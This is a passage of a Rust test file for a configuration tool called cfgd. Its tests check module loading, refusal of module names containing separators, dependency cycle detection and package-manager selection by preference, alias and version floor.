use super::*;
use std::collections::{BTreeMap, HashMap};

use std::path::Path;

use crate::config::{
    ModuleFileEntry, ModuleLockEntry, ModuleLockfile, ModulePackageEntry, ModuleSpec, parse_module,
};
use crate::errors::{CfgdError, ModuleError};
use crate::output::Role;
use crate::platform::Platform;
use crate::providers::{PackageManager, StubPackageManager as MockManager};
use crate::test_helpers::{
    linux_ubuntu_platform, macos_platform, make_manager_map, make_test_modules,
    test_package_context, test_printer, test_state,
};

// Cross-cutting tests reach into private helpers of submodules; expose them.
use super::git::resolve_subdir;

/// The package a resolution that must not have routed produced. A test whose
/// subject IS a bootstrap route matches the arm itself; every other one reads
/// its package through here, so an unexpected route fails by name.
fn package_of(resolution: PackageResolution) -> ResolvedPackage {
    match resolution {
        PackageResolution::Package(pkg) => *pkg,
        PackageResolution::Bootstrap(route) => {
            panic!("the package resolves to a manager; this one is a route: {route:?}")
        }
        PackageResolution::HeldByManager(held) => {
            panic!("the package resolves to a manager; this one is held: {held:?}")
        }
    }
}

// --- Module loading tests ---

#[test]
fn load_modules_empty_dir() {
    let dir = tempfile::tempdir().unwrap();
    let result = load_modules(dir.path()).unwrap();
    assert!(result.is_empty());
}

#[test]
fn load_modules_no_modules_dir() {
    let dir = tempfile::tempdir().unwrap();
    // No modules/ subdirectory
    let result = load_modules(dir.path()).unwrap();
    assert!(result.is_empty());
}

#[test]
fn load_single_module() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("nvim");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: nvim
spec:
  depends: [node]
  packages:
    - name: neovim
      minVersion: "0.9"
      prefer: [brew, snap, apt]
      aliases:
        snap: nvim
    - name: ripgrep
  files:
    - source: config/
      target: ~/.config/nvim/
"#,
    )
    .unwrap();

    let modules = load_modules(dir.path()).unwrap();
    assert_eq!(modules.len(), 1);
    let nvim = &modules["nvim"];
    assert_eq!(nvim.name, "nvim");
    assert_eq!(nvim.spec.depends, vec!["node"]);
    assert_eq!(nvim.spec.packages.len(), 2);
    assert_eq!(nvim.spec.packages[0].name, "neovim");
    assert_eq!(nvim.spec.packages[0].min_version, Some("0.9".to_string()));
    assert_eq!(nvim.spec.packages[0].prefer, vec!["brew", "snap", "apt"]);
    assert_eq!(
        nvim.spec.packages[0].aliases.get("snap"),
        Some(&"nvim".to_string())
    );
    assert_eq!(nvim.spec.packages[1].name, "ripgrep");
    assert_eq!(nvim.spec.files.len(), 1);
}

#[test]
fn load_module_name_mismatch_errors() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("wrong-name");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: actual-name
spec: {}
"#,
    )
    .unwrap();

    let result = load_modules(dir.path());
    assert!(result.is_err());
    let err = result.unwrap_err();
    assert!(err.to_string().contains("does not match"));
}

/// A module name is the OWNER half of every `module` drift row, so one
/// carrying a `/` or a `:` would attribute its own rows to a shorter name.
/// Refused at the load, which is what lets both crates read a row's owner as
/// "everything before the first separator" instead of guessing.
///
/// Only the `:` half is reachable from a directory listing — a `/` cannot
/// occur in one path component — but the refusal names both, because both are
/// separators the row grammar reads.
///
/// The listing is a POSIX-only arm: Windows refuses a `:` in a path component
/// outright, so no such directory can exist for the scan to meet. The refusal
/// itself is not Unix-only, and every path that reaches a name from somewhere
/// other than a directory listing — a source manifest's offer, a body's own
/// `metadata.name` — proves the same `a:b` refusal on every host.
#[cfg(not(windows))]
#[test]
fn a_module_name_carrying_a_drift_id_separator_is_refused() {
    let name = "a:b";
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join(name);
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec: {{}}\n"
        ),
    )
    .unwrap();

    let err = load_modules(dir.path())
        .err()
        .unwrap_or_else(|| panic!("a module named {name:?} must be refused"))
        .to_string();
    assert!(
        err.contains("module name"),
        "the refusal names the rule: {err}"
    );
}

/// A module a SOURCE delivers answers the same refusal as one on disk.
///
/// A source's manifest names the modules it offers, and cfgd both joins that
/// name onto the checkout to find the body and keys the module map by it — so
/// an offered `acme/tool` reaches outside the directory it was offered under
/// AND attributes its rows to a module called `acme`. Nothing about the name
/// came from this machine, which is exactly why the refusal cannot live in the
/// directory scan alone.
#[test]
fn a_source_delivered_module_name_carrying_a_separator_is_refused() {
    for name in ["a:b", "acme/tool"] {
        let dir = tempfile::tempdir().unwrap();
        let modules_dir = dir.path().join("modules");
        std::fs::create_dir_all(&modules_dir).unwrap();
        // No body for either offered name: the refusal precedes the join that
        // would look for one, so nothing has to be spelled on a filesystem —
        // and Windows would refuse to create the `a:b` component anyway. If the
        // refusal ever moved behind the join, the offer would find nothing and
        // be skipped silently, which is the panic below rather than a pass.
        let root = crate::modules::SourceModuleRoot {
            source_name: "acme".to_string(),
            priority: 10,
            modules_dir,
            offered: vec![name.to_string()],
            scripts_permitted: true,
            constraints: Default::default(),
        };

        let mut modules = HashMap::new();
        let err = crate::modules::load_source_modules(&[root], &mut modules)
            .err()
            .unwrap_or_else(|| panic!("a source offering {name:?} must be refused"))
            .to_string();
        assert!(
            err.contains("module name"),
            "the refusal names the rule: {err}"
        );
        assert!(modules.is_empty(), "a refused name composes nothing");
    }
}

/// A module BODY naming itself with a separator is refused where every loader
/// meets it.
///
/// `load_module` is the seam the remote-lockfile and source-delivered paths
/// both reach a body through, and it takes `metadata.name` as the module's
/// name with no directory to compare against — so a body whose own metadata
/// carries a separator is refused here, whatever the directory it arrived in
/// was called.
///
/// Both separators, from a directory named plainly: the name under test is
/// inside the body, so this is where the `:` refusal is proven on a host whose
/// filesystem would not let a directory carry one.
#[test]
fn a_module_body_naming_itself_with_a_separator_is_refused() {
    for name in ["a:b", "acme/tool"] {
        let dir = tempfile::tempdir().unwrap();
        let body = dir.path().join("plain-directory");
        std::fs::create_dir_all(&body).unwrap();
        std::fs::write(
            body.join("module.yaml"),
            format!(
                "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec: {{}}\n"
            ),
        )
        .unwrap();

        let err = crate::modules::load_module(&body)
            .err()
            .unwrap_or_else(|| panic!("a body naming itself {name:?} must be refused"))
            .to_string();
        assert!(
            err.contains("module name"),
            "the refusal names the rule: {err}"
        );
    }
}

#[test]
fn load_modules_wrong_kind_errors() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("bad");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Profile
metadata:
  name: bad
spec: {}
"#,
    )
    .unwrap();

    let result = load_modules(dir.path());
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("Module"));
}

const VALID_MODULE: &str = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: plain\n  version: 1.2.3\nspec: {}\n";
/// The version is not semver, so the file does not parse.
const INVALID_MODULE: &str = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: squote\n  version: '0.10'\nspec: {}\n";

fn write_module(modules_dir: &Path, name: &str, yaml: &str) {
    let dir = modules_dir.join(name);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("module.yaml"), yaml).unwrap();
}

/// A source delivering `body` for the module name `squote`.
fn source_offering_squote(modules_dir: &Path, body: &str) -> SourceModuleRoot {
    write_module(modules_dir, "squote", body);
    SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir: modules_dir.to_path_buf(),
        offered: vec!["squote".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    }
}

#[test]
fn loading_every_module_names_the_invalid_one_and_its_file() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    write_module(&modules_dir, "plain", VALID_MODULE);
    write_module(&modules_dir, "squote", INVALID_MODULE);

    let err = load_modules(dir.path()).unwrap_err();
    let file = crate::to_posix_string(modules_dir.join("squote/module.yaml"));
    assert!(
        err.to_string()
            .starts_with(&format!("module 'squote' ({file}): ")),
        "the module and its file lead the error: {err}"
    );
    // The names are added around a config failure, which stays one to a script.
    assert_eq!(
        crate::exit::exit_code_for_error(&err),
        crate::exit::ExitCode::ConfigInvalid
    );
    assert_eq!(err.kind(), "config");

    // A name that does not match its directory parses, and is refused with the
    // file too.
    let renamed = tempfile::tempdir().unwrap();
    write_module(&renamed.path().join("modules"), "other", VALID_MODULE);
    let err = load_modules(renamed.path()).unwrap_err().to_string();
    let file = crate::to_posix_string(renamed.path().join("modules/other/module.yaml"));
    assert!(
        err.contains("does not match metadata.name 'plain'") && err.contains(&file),
        "the mismatch names the file: {err}"
    );
}

/// A git checkout is a directory named after a commit, so its failure is
/// reported under the module's name.
#[test]
fn a_module_loaded_from_a_checkout_is_reported_under_its_own_name() {
    let dir = tempfile::tempdir().unwrap();
    write_module(dir.path(), "0123abcd", INVALID_MODULE);
    let err = load_module_as("squote", &dir.path().join("0123abcd"))
        .unwrap_err()
        .to_string();
    assert!(err.starts_with("module 'squote' ("), "{err}");
}

#[test]
fn one_declared_module_loads_beside_invalid_ones() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    write_module(&modules_dir, "plain", VALID_MODULE);
    write_module(&modules_dir, "squote", INVALID_MODULE);
    std::fs::write(
        dir.path().join("modules.lock"),
        "modules:\n  - name: locked\n    url: not-a-git-url\n    pinnedRef: v1.0.0\n    commit: abc123\n    integrity: sha256:0\n",
    )
    .unwrap();
    // The source's body of the same name is valid, and must not stand in for
    // the local one that is not.
    let source_dir = tempfile::tempdir().unwrap();
    let roots = [source_offering_squote(
        source_dir.path(),
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: squote\nspec: {}\n",
    )];
    let cache = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let declared = DeclaredModules::open(dir.path(), Some(cache.path()), &roots).unwrap();
    assert_eq!(declared.names(), ["locked", "plain", "squote"]);
    let plain = declared.load("plain", &printer).unwrap().unwrap();
    assert_eq!(plain.version.as_deref(), Some("1.2.3"));
    assert!(declared.load("nothing", &printer).unwrap().is_none());
    let err = declared.load("squote", &printer).unwrap_err().to_string();
    assert!(err.contains("module 'squote'"), "{err}");

    // The locked module is fetched by a load that may fetch, and is absent to
    // one that may not.
    let err = declared.load("locked", &printer).unwrap_err().to_string();
    assert!(err.contains("not a git URL"), "{err}");
    assert!(declared.load_cached("locked").unwrap().is_none());
    std::fs::write(
        dir.path().join("modules.lock"),
        "modules:\n  - name: locked\n    url: https://example.com/locked.git\n    pinnedRef: v1.0.0\n    commit: 0123456789abcdef0123456789abcdef01234567\n    integrity: sha256:0\n",
    )
    .unwrap();
    let declared = DeclaredModules::open(dir.path(), Some(cache.path()), &roots).unwrap();
    assert!(
        declared.load_cached("locked").unwrap().is_none(),
        "the cache does not hold it, and nothing fetches it"
    );

    // With the local one gone the source's body answers, tagged with its
    // source.
    std::fs::remove_dir_all(modules_dir.join("squote")).unwrap();
    let declared = DeclaredModules::open(dir.path(), Some(cache.path()), &roots).unwrap();
    let squote = declared.load("squote", &printer).unwrap().unwrap();
    assert_eq!(squote.origin.as_deref(), Some("team"));
}

#[test]
fn resolving_modules_loads_only_the_ones_the_set_reaches() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    write_module(&modules_dir, "plain", VALID_MODULE);
    write_module(
        &modules_dir,
        "needs-squote",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: needs-squote\nspec:\n  depends: [squote]\n",
    );
    let source_dir = tempfile::tempdir().unwrap();
    let roots = [source_offering_squote(source_dir.path(), INVALID_MODULE)];
    let managers = make_manager_map(&[]);
    let platform = linux_ubuntu_platform();
    let cache = tempfile::tempdir().unwrap();
    let printer = test_printer();
    let resolve = |name: &str| {
        resolve_modules(
            &[name.to_string()],
            dir.path(),
            cache.path(),
            &roots,
            &platform,
            &managers,
            None,
            &printer,
            &refuse_floor_bootstrap,
        )
    };

    let resolved = resolve("plain").expect("the invalid module is not in this set");
    assert_eq!(resolved.len(), 1);
    // Reached through `depends:`, the same body is the run's failure.
    let err = resolve("needs-squote").unwrap_err().to_string();
    assert!(err.contains("module 'squote'"), "{err}");
}

// --- Dependency resolution tests ---

#[test]
fn dependency_order_single_no_deps() {
    let modules = make_test_modules(&[("nvim", &[])]);
    let order = resolve_dependency_order(&["nvim".into()], &modules).unwrap();
    assert_eq!(order, vec!["nvim"]);
}

#[test]
fn dependency_order_linear_chain() {
    let modules = make_test_modules(&[("a", &[]), ("b", &["a"]), ("c", &["b"])]);
    let order = resolve_dependency_order(&["c".into()], &modules).unwrap();
    assert_eq!(order, vec!["a", "b", "c"]);
}

#[test]
fn dependency_order_diamond() {
    let modules = make_test_modules(&[
        ("base", &[]),
        ("left", &["base"]),
        ("right", &["base"]),
        ("top", &["left", "right"]),
    ]);
    let order = resolve_dependency_order(&["top".into()], &modules).unwrap();
    // base must come first, then left and right (alphabetical among peers), then top
    assert_eq!(order[0], "base");
    assert!(order.contains(&"left".to_string()));
    assert!(order.contains(&"right".to_string()));
    assert_eq!(order.last().unwrap(), "top");
}

#[test]
fn dependency_order_cycle_detected() {
    let modules = make_test_modules(&[("a", &["b"]), ("b", &["a"])]);
    let result = resolve_dependency_order(&["a".into()], &modules);
    assert!(result.is_err());
    let err = result.unwrap_err();
    assert!(err.to_string().contains("cycle"));
}

#[test]
fn dependency_order_missing_dependency() {
    let modules = make_test_modules(&[("a", &["missing"])]);
    let result = resolve_dependency_order(&["a".into()], &modules);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("missing"));
}

#[test]
fn dependency_order_module_not_found() {
    let modules: HashMap<String, LoadedModule> = HashMap::new();
    let result = resolve_dependency_order(&["nonexistent".into()], &modules);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("nonexistent"));
}

#[test]
fn dependency_order_multiple_requested() {
    let modules = make_test_modules(&[("base", &[]), ("nvim", &["base"]), ("tmux", &["base"])]);
    let order = resolve_dependency_order(&["nvim".into(), "tmux".into()], &modules).unwrap();
    assert_eq!(order[0], "base");
    assert!(order.contains(&"nvim".to_string()));
    assert!(order.contains(&"tmux".to_string()));
    assert_eq!(order.len(), 3);
}

#[test]
fn dependency_order_three_node_cycle() {
    let modules = make_test_modules(&[("a", &["c"]), ("b", &["a"]), ("c", &["b"])]);
    let result = resolve_dependency_order(&["a".into()], &modules);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("cycle"));
}

/// F4: the cycle's member list is built from a `HashSet`, whose iteration
/// order is `RandomState` (reshuffled per process). Sorting before the
/// `Err` fixes it to alphabetical, so the message is byte-identical every
/// run instead of just "some order that happens to look stable within one
/// process". Runs the same cycle detection many times over one process to
/// prove it never drifts, and pins the exact sorted member list.
#[test]
fn dependency_order_cycle_chain_is_sorted_every_run() {
    let modules = make_test_modules(&[
        ("zeta", &["mid"]),
        ("mid", &["alpha"]),
        ("alpha", &["zeta"]),
    ]);
    let expected = "module dependency cycle: [\"alpha\", \"mid\", \"zeta\"]";
    for _ in 0..50 {
        let result = resolve_dependency_order(&["zeta".into()], &modules);
        let err = result.unwrap_err();
        assert_eq!(
            err.to_string(),
            expected,
            "cycle member list must be sorted and identical on every run"
        );
    }
}

// --- Package resolution tests ---

#[test]
fn resolve_package_simple_native() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let mut result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.canonical_name, "ripgrep");
    assert_eq!(result.resolved_name, "ripgrep");
    assert_eq!(result.manager, "brew");
    // With no `minVersion` nothing about the choice depends on what brew
    // offers, so resolution leaves the price unasked; a surface that renders
    // one fills it.
    assert_eq!(result.version, None);
    fill_available_versions(std::slice::from_mut(&mut result), &managers);
    assert_eq!(result.version, Some("14.1.0".into()));
}

/// A bare `- name: npm` means "npm on this machine". apt is Ubuntu's default
/// and does not hold it; brew is available and does. Resolving to apt planned
/// `apt-get install npm` — six hundred node-* debs — on a machine whose own
/// bootstrap had put npm on it through brew one run earlier.
#[test]
fn a_bare_entry_resolves_to_the_available_manager_that_already_holds_it() {
    let apt = MockManager::new("apt").with_package("npm", "9.2.0");
    let brew = MockManager::new("brew").with_installed(&["npm"]);
    let managers = make_manager_map(&[("apt", &apt), ("brew", &brew)]);
    let platform = linux_ubuntu_platform();
    let printer = test_printer();
    let state = test_state();
    let cx = test_package_context(&printer, &state);

    let entry = ModulePackageEntry {
        name: "npm".into(),
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, Some(&cx))
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "brew", "the manager that holds npm wins");
    assert!(
        !result.manager_declared,
        "cfgd chose the holder; the author named no manager"
    );

    // Nothing to read from: the platform default stands, as it always has.
    let unread = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(unread.manager, "apt");
}

/// `prefer` is an AUTHORED order and a statement about WHICH manager. With
/// brew holding npm, `prefer: [apt]` still resolves to apt — the author said
/// so — and the plan installs it there.
#[test]
fn an_authored_prefer_list_outranks_the_manager_that_holds_the_package() {
    let apt = MockManager::new("apt").with_package("npm", "9.2.0");
    let brew = MockManager::new("brew").with_installed(&["npm"]);
    let managers = make_manager_map(&[("apt", &apt), ("brew", &brew)]);
    let platform = linux_ubuntu_platform();
    let printer = test_printer();
    let state = test_state();
    let cx = test_package_context(&printer, &state);

    let entry = ModulePackageEntry {
        name: "npm".into(),
        prefer: vec!["apt".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, Some(&cx))
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "apt", "an authored prefer list is honoured");
    assert!(result.manager_declared);
}

/// The holder's own alias is what it is asked about, and a denied manager is
/// never a holder: `aliases: {brew: node}` with brew holding `node` resolves
/// to brew under that name; `deny: [brew]` falls back to the default.
#[test]
fn a_holder_is_asked_under_its_alias_and_never_when_denied() {
    let apt = MockManager::new("apt").with_package("npm", "9.2.0");
    let brew = MockManager::new("brew").with_installed(&["node"]);
    let managers = make_manager_map(&[("apt", &apt), ("brew", &brew)]);
    let platform = linux_ubuntu_platform();
    let printer = test_printer();
    let state = test_state();
    let cx = test_package_context(&printer, &state);

    let aliased = ModulePackageEntry {
        name: "npm".into(),
        aliases: [("brew".to_string(), "node".to_string())]
            .into_iter()
            .collect(),
        ..Default::default()
    };
    let result = resolve_package(&aliased, "nvim", &platform, &managers, Some(&cx))
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(
        (result.manager.as_str(), result.resolved_name.as_str()),
        ("brew", "node")
    );

    let denied = ModulePackageEntry {
        deny: vec!["brew".into()],
        ..aliased
    };
    let result = resolve_package(&denied, "nvim", &platform, &managers, Some(&cx))
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "apt");
}

#[test]
fn resolve_package_with_prefer_list() {
    let brew = MockManager::new("brew").unavailable();
    // These two agree with `resolve_package_min_version_check`'s fixtures on
    // purpose. A version query is memoized per `(manager, package)` for the
    // process, so two tests claiming that one manager offers two different
    // versions of one package would be claiming two different machines, and
    // whichever ran second would read the other's answer.
    let apt = MockManager::new("apt").with_package("neovim", "0.6.1");
    let snap = MockManager::new("snap").with_package("nvim", "0.10.3");
    let managers = make_manager_map(&[("brew", &brew), ("apt", &apt), ("snap", &snap)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["brew".into(), "snap".into(), "apt".into()],
        aliases: [("snap".to_string(), "nvim".to_string())]
            .into_iter()
            .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    // brew is unavailable, so snap should be tried next
    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "snap");
    assert_eq!(result.resolved_name, "nvim"); // alias applied
    assert_eq!(result.version, Some("0.10.3".into()));
}

#[test]
fn resolve_package_min_version_check() {
    let apt = MockManager::new("apt").with_package("neovim", "0.6.1");
    let snap = MockManager::new("snap").with_package("nvim", "0.10.3");
    let managers = make_manager_map(&[("apt", &apt), ("snap", &snap)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["apt".into(), "snap".into()],
        aliases: [("snap".to_string(), "nvim".to_string())]
            .into_iter()
            .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    // apt has 0.6.1 which is < 0.9, so snap (0.10.3) should be chosen
    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "snap");
    assert_eq!(result.version, Some("0.10.3".into()));
}

/// A floor nobody can parse is a report, not a rejection: rejecting every
/// candidate on it deletes the package from the plan entirely, which is the
/// resolver's spelling of the invented-drift class — the verify pass owns the
/// check error instead.
#[test]
fn resolve_package_keeps_a_candidate_a_malformed_floor_could_not_judge() {
    let apt = MockManager::new("apt").with_package("neovim", "0.6.1");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: Some(">=0.9".into()),
        prefer: vec!["apt".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .expect("the package still resolves");
    assert_eq!(result.manager, "apt");
    assert_eq!(
        result.min_version.as_deref(),
        Some(">=0.9"),
        "and the declaration travels on, for the check that names it"
    );
}

/// A manager that cannot state what it OFFERS has shown nothing about the
/// floor, so dropping the candidate on that answer deleted the package from
/// the plan and aborted every command at config resolution. The declaration
/// travels on instead, for the live check that owns the report.
#[test]
fn resolve_package_keeps_a_candidate_whose_manager_states_no_version() {
    let quiet = MockManager::new("quiet-mgr");
    let managers = make_manager_map(&[("quiet-mgr", &quiet)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "silent-pkg".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["quiet-mgr".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .expect("the package still resolves");
    assert_eq!(result.manager, "quiet-mgr");
    assert_eq!(result.version, None, "nothing was proven about the offer");
    assert_eq!(
        result.min_version.as_deref(),
        Some("0.9"),
        "and the floor travels on, for the check that names it"
    );
}

/// A proven candidate outranks an earlier silent one: the author can observe
/// which manager meets the floor, and that is the choice this order has always
/// made.
#[test]
fn resolve_package_prefers_a_proven_candidate_over_an_earlier_silent_one() {
    let quiet = MockManager::new("quiet-first");
    let loud = MockManager::new("loud-second").with_package("paired-pkg", "1.4.0");
    let managers = make_manager_map(&[("quiet-first", &quiet), ("loud-second", &loud)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "paired-pkg".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["quiet-first".into(), "loud-second".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .expect("the package resolves");
    assert_eq!(result.manager, "loud-second");
    assert_eq!(result.version, Some("1.4.0".into()));
}

/// A candidate that PROVES it offers below the floor is a fact and is passed
/// over; the silent candidate ahead of it is what the entry falls back to.
#[test]
fn resolve_package_falls_back_to_the_silent_candidate_when_the_proven_one_is_below() {
    let quiet = MockManager::new("quiet-ahead");
    let low = MockManager::new("low-behind").with_package("shortfall-pkg", "0.2.0");
    let managers = make_manager_map(&[("quiet-ahead", &quiet), ("low-behind", &low)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "shortfall-pkg".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["quiet-ahead".into(), "low-behind".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .expect("the package resolves");
    assert_eq!(result.manager, "quiet-ahead");
    assert_eq!(result.version, None);
}

/// A version the manager cannot compare has shown nothing about the floor
/// either, so the package stays in the plan for the manager that offers it, and
/// a later candidate proven to meet the floor still wins.
#[test]
fn resolve_package_keeps_a_candidate_offering_a_version_it_cannot_compare() {
    let platform = linux_ubuntu_platform();
    for (name, offered) in [
        ("patch-letter-pkg", "1.9.15p5-3ubuntu5"),
        ("tilde-rc-pkg", "2.3.0~rc1-1"),
        ("four-part-pkg", "1.2.3.4-1"),
    ] {
        let odd = MockManager::new("odd-first").with_package(name, offered);
        let low = MockManager::new("low-second").with_package(name, "0.2.0");
        let high = MockManager::new("high-third").with_package(name, "1.10.0");
        let entry = ModulePackageEntry {
            name: name.into(),
            min_version: Some("1.0".into()),
            prefer: vec!["odd-first".into(), "low-second".into(), "high-third".into()],
            ..Default::default()
        };
        let chosen = |managers: &[(&str, &dyn PackageManager)]| {
            let managers = make_manager_map(managers);
            let resolved = resolve_package(&entry, "m", &platform, &managers, None)
                .unwrap()
                .map(package_of)
                .expect("the package resolves");
            (resolved.manager, resolved.min_version)
        };
        let floor = Some("1.0".to_string());
        assert_eq!(
            chosen(&[("odd-first", &odd), ("low-second", &low)]),
            ("odd-first".to_string(), floor.clone()),
            "{offered}"
        );
        assert_eq!(
            chosen(&[("odd-first", &odd), ("high-third", &high)]),
            ("high-third".to_string(), floor),
            "{offered}"
        );
    }
}

#[test]
fn resolve_package_unresolvable() {
    let apt = MockManager::new("apt").with_package("neovim", "0.6.1");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["apt".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None);
    let err = result.unwrap_err().to_string();
    assert!(err.contains("cannot be resolved"), "{err}");
    assert!(
        err.contains("every available manager offers a version below the declared minVersion 0.9"),
        "the refusal says WHICH of the two things it is, since a manager that \
         was never asked successfully satisfies nothing either: {err}"
    );
}

/// A floor every available manager is proven below, for a package that names a
/// manager this host can bootstrap, is a DECISION.
#[test]
fn a_floor_no_manager_meets_resolves_to_a_bootstrap_route() {
    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    // `MockManager` hardcodes its method, and the claim below is about WHICH
    // method the route reads, so the stand-in for the absent manager is the
    // mock that names one. Both implement `PackageManager`, so one map holds
    // them.
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "cargo".into(),
        min_version: Some("1.85".into()),
        prefer: vec!["apt".into()],
        aliases: [("dnf".to_string(), "rust-cargo".to_string())].into(),
        ..Default::default()
    };

    let route = match resolve_package(&entry, "nvim", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::Bootstrap(route))) => route,
        other => panic!("a bootstrappable manager is a route: {other:?}"),
    };
    assert_eq!(
        route.aliases,
        ["rust-cargo"],
        "what another manager lists it as"
    );
    assert_eq!(route.package, "cargo");
    assert_eq!(route.module, "nvim");
    assert_eq!(
        (route.found_in.as_str(), route.found.as_str()),
        ("apt", "1.75")
    );
    assert_eq!(route.floor, "1.85");
    assert_eq!(
        route.via, "rustup",
        "the route is the manager's OWN cascade"
    );
}

/// A package that is not a manager, or one no host can bootstrap, keeps the
/// refusal.
#[test]
fn a_floor_on_a_package_that_names_no_bootstrappable_manager_still_refuses() {
    let apt = MockManager::new("apt").with_package("neovim", "0.6.1");
    // Registered, bootstrappable and not a candidate: the only thing between
    // this entry and a route is that `neovim` names no manager, so the claim
    // rests on the lookup by name; the registry is not empty.
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: Some("0.9".into()),
        prefer: vec!["apt".into()],
        ..Default::default()
    };
    let err = resolve_package(&entry, "nvim", &linux_ubuntu_platform(), &managers, None)
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("every available manager offers a version below the declared minVersion 0.9"),
        "{err}"
    );
}

/// A manager already on this host has nothing left to bootstrap, so a floor it
/// falls short of is a verdict about the machine. The declaration stands. The
/// clause names the manager, the version it reports and the
/// raise, and a reader asking what the machine looks like gets an answer for
/// every other entry beside it.
#[test]
fn a_floor_a_held_manager_falls_short_of_resolves_and_names_the_raise() {
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
